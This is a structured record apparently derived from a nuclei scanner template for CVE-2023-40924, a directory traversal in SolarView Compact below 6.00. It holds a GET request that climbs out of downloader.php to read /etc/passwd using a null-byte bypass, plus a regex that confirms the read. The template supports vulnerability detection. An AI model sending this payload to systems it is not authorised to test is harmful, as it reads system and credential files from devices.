# Slot: aba735e1bdadbca4
## Domain
security/nuclei/high

## Invariant
SolarView Compact < 6.00 - Directory Traversal

## Context
tags: cve, cve2023, lfi, solarview, contec, traversal, vuln
cwe: CWE-22
provenance: nuclei-templates/http/cves/2023/CVE-2023-40924.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/downloader.php?file=../../../../../../../../../../etc/passwd%00.jpg']

## Gate
- regex part=body values=['root:.*:0:0:'] cond=or
- status part=body values=[200] cond=or

## Embedding
6esABRf9CQf6/xf0HBAK+/wKFwIa+w327xME7e3HAPL5+A/6+PT+/wL+6ATm9Qj/DfwI+/kN9PMRDAQIGArGEgoCDe7qBwP96Q4TDez1Afj1//r9ERH/Ex4A+ekECuwHJ/P8f+4XBAEMAfz1D/QEDRvmAfMDCAwU+vId8wgHFBUCHAUM7wIBDQr1COb+AQnx/A3gBQPvDxnp/fz9BfbqEQT79ikF0gIWAgLxDwz2AP/kE/wS8f3zDQYB7wMA9+P18AzzAwQE+PIpA/QU6fLu4PwF9v0PBuEF+gUb+/b7+ZD67Af18wUK/vQLG/Pp9PoN9+sG9fTx6gYIMwAK8AscBuv+//4T/fsFDfLfCvIHBh37/Pv/BB388Af3//T+Cf4IBQf6FO/8De3y8Q/uCAn7Agz8/P4GEPYP9w7/9Pkq/58AD/jyDxP5/P74+gD5EgIiD/oF/QU5AvwH7xD8BucAIAACDgkFB/MOB/oRAO0P+vLy/v/sBgoGAPTwAxn3Gg3+

## Metadata
- source: marked
- severity: high
